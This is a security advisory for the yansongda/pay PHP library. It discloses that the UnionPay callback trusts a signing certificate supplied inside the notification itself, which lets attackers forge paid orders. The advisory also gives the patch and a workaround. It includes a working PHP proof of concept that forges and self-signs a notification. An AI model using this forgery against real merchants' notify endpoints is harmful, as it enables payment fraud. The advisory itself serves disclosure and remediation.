---
title: UnionPay callback trusts an attacker-supplied verification certificate
summary: The UnionPay callback checks a notification's signature against a certificate sent in that same notification, so anyone can forge one and get an unpaid order marked as paid.
ghsa: GHSA-v3c4-78qp-wj3v
repo: yansongda/pay
severity: high
cvss: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N
score: 7.5
cwes: [CWE-290, CWE-295, CWE-347]
kind: signature
ecosystem: packagist
packages:
  - { name: yansongda/pay, affected: '<= 3.7.20', patched: 3.7.21 }
fixes:
  - https://github.com/yansongda/pay/pull/1241
  - https://github.com/yansongda/pay/pull/1242
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: hgrgr, role: reporter }
  - { login: arpitjain099, role: reporter }
  - { login: yansongda, role: remediation_developer }
timeline:
  - { date: 2026-10-13, event: reported }
  - { date: 2026-11-29, event: patched }
  - { date: 2026-11-29, event: released, note: 3.7.21 }
  - { date: 2026-11-29, event: published }
links:
  - { label: 3.7.21 release notes, url: 'https://github.com/yansongda/pay/releases/tag/v3.7.21' }
---

## Summary

The UnionPay callback handler verifies a payment notification's signature using a certificate taken from the notification itself, so an attacker who can reach the merchant's notify URL can forge a valid "payment succeeded" callback without any UnionPay key. `Pay::unipay()->callback()` reads the request body, and `CallbackPlugin` passes the body's `signPubKeyCert` field straight into `verify_unipay_sign()` as the public key to check `signature` against. There is no validation that the certificate chains to UnionPay, so a self-signed certificate is trusted. An attacker signs a forged notification with their own key, includes their own certificate, and the SDK accepts it; the merchant application then treats an unpaid order as paid.

## Proof of concept

Reproduced against the Composer-installed package (`composer require yansongda/pay`, v3.7.20) on PHP 8.3.

```php
use function Yansongda\Pay\verify_unipay_sign;
// merchant has the genuine UnionPay cert configured
$config = ['unipay_public_cert_path' => '/path/to/genuine-unionpay.cer'];
// attacker's own keypair + self-signed cert, and a forged notification body
$pk = openssl_pkey_new(['private_key_bits' => 2048]);
$csr = openssl_csr_new(['commonName' => 'attacker'], $pk);
openssl_x509_export(openssl_csr_sign($csr, null, $pk, 365), $attackerCert);
$contents = 'orderId=VICTIM-ORDER-1&respCode=00&txnAmt=1&queryId=FORGED';
openssl_sign(hash('sha256', $contents), $sig, $pk, 'sha256');
verify_unipay_sign($config, $contents, base64_encode($sig), $attackerCert); // returns (accepts)
```

The call returns without throwing, so the forged notification is accepted even though the configured certificate is genuine. With no `signPubKeyCert` supplied the same signature is rejected (`InvalidSignException`), and a signature by a different key with the attacker certificate is rejected too, confirming the accept is a real verification against the injected certificate. In the live flow the attacker POSTs the forged fields plus `signature` and `signPubKeyCert` to the merchant's UnionPay notify endpoint.

## Impact

Any application using the UnionPay callback can be told an order is paid when it is not. The attacker needs only the public notify URL and the order parameters the application reads; no UnionPay credentials, configuration mistake, or privileged access is required.

## Patched

- `3.7.21` (3.7 branch)
- `3.8.0-beta.10` (3.8 branch)

`verify_unipay_sign()` (3.7) / `UnipayTrait::verifyUnipaySign()` (3.8) no longer trusts the `signPubKeyCert` taken from the notification. The certificate carried in the request body is only used when:

1. its public key matches the merchant-configured `unipay_public_cert_path`, or
2. `unipay_root_cert_path` and `unipay_middle_cert_path` are configured **and** the certificate passes the UnionPay checks: validity period, certificate chain (leaf → middle CA → root CA) and holder identity (the third `@`-separated segment of the Subject CN must be `中国银联股份有限公司`). This mirrors the official UnionPay acp-sdk `CertUtil.verifyCertificate()` flow.

In every other case the certificate from the request body is ignored and the merchant-configured `unipay_public_cert_path` is used for signature verification. A new exception code `SIGN_UNIPAY_CERT_UNTRUSTED` (9502) is raised when no trusted key is available.

## Workaround

If upgrading is not possible, do not trust `signPubKeyCert`: remove it from the callback payload before calling `callback()`, and/or always confirm the order status against the UnionPay query API before releasing goods or credit.

## Credits

Reported by @NotAFlightRisk, @hgrgr and @arpitjain099 - the duplicate reports have been consolidated into this advisory.
